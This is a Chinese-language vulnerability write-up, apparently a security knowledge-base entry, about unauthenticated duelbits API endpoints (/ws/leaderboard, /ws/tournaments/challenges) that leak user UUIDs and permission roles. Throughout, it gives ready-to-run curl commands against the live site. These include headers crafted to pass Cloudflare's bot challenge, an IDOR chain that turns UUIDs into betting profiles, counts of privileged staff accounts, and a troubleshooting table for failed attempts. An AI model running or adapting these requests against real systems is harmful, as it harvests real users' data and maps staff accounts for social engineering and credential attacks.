# duelbits /ws 排行榜 + 挑战列表：零凭据批量回吐账号画像 → 匿名枚举内部权限角色账号

## 1. 前置

- **零 Cookie / 零 Authorization / 零 Token**。
- 必须带桌面浏览器指纹头，否则先吃 Cloudflare Managed Challenge：
  `User-Agent`（Chrome 130 桌面）、`sec-ch-ua`、`Accept-Language: en-US,en;q=0.9`、`Origin: https://duelbits.com`。
- **必须直连**：`curl -sk --noproxy '*' --path-as-is`。走本机/平台 mitm 代理会改写请求、得到全阴性假结论。
- 串行 ≥1.6s，只做 GET，不写业务数据。

## 2. 建基线（必须先做，否则无法区分真 200 与 catch-all/SPA 兜底）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
H='https://duelbits.com'
C=(--noproxy '*' --path-as-is -sk -A "$UA" -H 'Accept-Language: en-US,en;q=0.9' -H 'Origin: https://duelbits.com')

# 基线 A：不存在的单段路径
curl "${C[@]}" "$H/ws/zz-nonexist-9182?cb=$RANDOM"
#  → 404 / 44B / {"statusCode":404,"code":"general.NotFound"}
#    sha256 前16位 = de32f671421400b4

# 基线 B：同深度不存在的两段路径（排除通配 :id 路由造成的假阳性）
curl "${C[@]}" "$H/ws/zz-nonexist-9182/qq-nonexist-7731?cb=$RANDOM"
#  → 404 / 44B，sha256 同上（逐字节一致）
```

**判据**：后面任何 200 若字节数远大于 44 且是 JSON，才是真实响应；若同样回 44B/404 说明目标侧路径或指纹头不对。

## 3. 主入口 A：`GET /ws/leaderboard`（漏洞本体）

```bash
curl "${C[@]}" "$H/ws/leaderboard?cb=$RANDOM" -o resp_lb.json
#  → HTTP 200 / 69781B / application/json
```

响应结构：

```json
{
  "standings": {
    "daily":  {"payTime": 1794614400000, "standings": [ /* 100 条 */ ]},
    "weekly": {"payTime": 1794787200000, "standings": [ /* 250 条 */ ]},
    "user": null
  },
  "rewards": {"daily": {"...": "100 档"}, "weekly": {"...": "250 档"}}
}
```

每条 `standings[i]` 形如：

```json
{"user": {"id": "<uuid>", "displayName": "Brettisnumber1", "registered": 1781577153137,
          "authRole": 0, "level": 19, "verified": true, "progress": 0.609499584},
 "amount": 28180000}
```

统计口径（实测值）：

- daily 100 + weekly 250 = 350 条记录，**distinct user id = 292**（同一用户可同时上日榜/周榜）。
- `authRole` 分布：`{0: 318, 1: 8, 15: 22, 11: 1, 17: 1}`。
- **去重后 authRole > 0 的账号 26 个**：`role=15` 十八个（运营/管理档）、`role=11` 一个（AirAffiliate，联盟角色）、`role=17` 一个、`role=1` 七个。
- 字段扫描（小写全域计数）：`email / wallet / balance / address / kyc / phone / token / secret / deposit / withdraw / order` **全部为 0** ⇒ 不含 PII 与资金字段，只有账号属性 + 投注额。

## 4. 主入口 B：`GET /ws/tournaments/challenges`（同族第二入口）

```bash
curl "${C[@]}" "$H/ws/tournaments/challenges?cb=$RANDOM" -o resp_tc.json
#  → HTTP 200 / 27380B
```

```json
{"count": {"ongoingCount": 52, "claimedCount": 264, "myChallengesCount": 0, "totalCount": 316},
 "ongoing": [{"id": "<challenge-uuid>",
              "creator": {"id": "<uuid>", "displayName": "Ceci123", "suggestedName": "User 9d497",
                          "authRole": 15, "affiliateCode": "cecik12", "level": 0},
              "restrictions": [{"type": "affiliate-user-id", "value": "<uuid>"}]}]}
```

另一 creator 为站方账号：`{"displayName": "Duelbits", "authRole": 9, "verified": true}`。

## 5. 放大：UUID → 完整画像

```bash
curl "${C[@]}" "https://ws.duelbits.com/user/<uuid>/profile?cb=$RANDOM"
#  → 200 / 155B ~ 3049B 视用户而定
#    站方账号：{"id":"<uuid>","displayName":"Duelbits","registered":1741700733034,"authRole":9,"verified":true}
#    普通用户：{"displayName":"xote","wagered":1807984379,"totalBets":51765,"averageBet":34926,...}
```

判据：`wagered / totalBets / averageBet` 出现且随 UUID 变化 ⇒ 画像读取成立（该 IDOR 本身另见 kb#28824，本条只把它作为放大链）。

## 6. 双入口 / 同后端确认

```bash
curl "${C[@]}" "https://ws.duelbits.com/leaderboard?cb=$RANDOM"            # 200 / 69743B，同结构
curl "${C[@]}" "https://ws.duelbits.com/tournaments/challenges?cb=$RANDOM" # 200 / 27380B，与主站形态逐字节相同
```

`sha256` 前缀 `eb9b39f9e7624b7a` 相同 ⇒ `duelbits.com/ws/*` 与 `ws.duelbits.com/*` 是同一后端，任选信道。

## 7. 阴性对照（必做）

| 对照 | 响应 | 结论 |
|---|---|---|
| `GET /ws/zz-nonexist-9182` | 404 / 44B / `general.NotFound` | catch-all 指纹基线 |
| `GET /ws/zz-nonexist-9182/qq-nonexist-7731` | 404 / 44B 同 sha | 不存在通配 `:id` 路由，200 不是假阳性 |
| `POST /ws/vault/deposit` 空体 | 403 / 45B | 鉴权层存在 |
| `POST /ws/vault/withdraw` 空体 | 403 / 45B | 同上 |
| `POST /ws/tournaments/challenges` 空体 | 403 / 45B | **写**受保护，**读**未保护（同路径 GET 200） |
| `GET /ws/user/fetch-data` | 403 `{"statusCode":403,"code":"general.Forbidden"}` | 同族敏感路径有门，本例端点漏挂 |

同路径 GET 与 POST 的 403/200 差分，是本条最有力的「鉴权未覆盖读端点」证据。

## 8. 判据汇总

成立需同时满足：

1. 基线 44B/404 指纹确认；
2. `/ws/leaderboard` 零凭据 200 且响应含 `standings.*.standings[].user.authRole`；
3. 同深度随机路径仍 404/44B（排除 catch-all）；
4. 同主机的写端点仍 403（证明不是全站无鉴权）；
5. 两个域响应同构（同后端）。

## 9. 影响与边界（如实标注）

- **已实证**：一次零凭据请求拿到 292 个真实账号的 UUID + displayName + 毫秒注册时间 + 权限角色 + 实名状态 + 等级 + 进度；其中 26 个是非零权限角色（18×role=15、1×role=11、1×role=17、7×role=1）。
- **可放大**：这些 UUID 直接换取 `wagered / totalBets / averageBet` 画像。
- **未取得**：email、余额、钱包地址、KYC、订单 —— 这些仍在 403 之后。
- **危害定性**：内部权限角色账号清单匿名可得 + 批量 UUID 采集器；可与社工、凭据复用验证、后续 IDOR 串联，但**不构成账号接管**，故 medium。
- **证伪条件**：若站内公开榜单页本身在 UI 渲染 `registered / authRole / verified / progress` 四字段，则属设计公开应降级。本轮只做了 JSON 与前端 chunk 比对：`useSEOText-CjqZtPjK.js` 里榜单行只映射 `displayName` 与 `amount`（`{id: e.user.id, rank: t, player: e.user.displayName, points: e.amount, ...}`），未见上述四字段的渲染路径，但未做浏览器渲染实测，故保留该不确定性。
- 若 `authRole` 只是展示用等级而非真实权限位，影响应降为内部信息泄露。但其值域（0/1/9/11/15/17）与站方账号 `authRole=9` 同时出现，强烈指示为权限角色枚举。

## 10. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 + HTML「Just a moment...」/ 5639B | 缺桌面 UA / `sec-ch-ua` / `Accept-Language`，被 Cloudflare Managed Challenge 拦 |
| curl 000 / TLS EOF | 走了本机或平台 mitm 代理；必须 `--noproxy '*'` |
| 200 但只有几十字节 HTML | 打到了前端域或 SPA 兜底；确认路径前缀 `/ws/` 或改用 `ws.duelbits.com` |
| 404 / 44B | 路径写错，或目标版本已收紧；先复核基线 |
| 200 但 `standings` 为空 | `cb` 缓存参数缺失导致命中空缓存，加随机 `?cb=` |
| 路径中的 `..`/编码被归一化 | 加 `--path-as-is`（本条不需要穿越，但同站其它测试需要） |

## 11. 检索词

duelbits、leaderboard、tournaments、challenges、authRole、role=15、role=9、role=11、role=17、权限角色、角色枚举、账号画像、UUID 采集、displayName、registered、verified、progress、wagered、totalBets、averageBet、ws、Cloudflare Managed Challenge、sec-ch-ua、general.NotFound、44B 基线、零凭据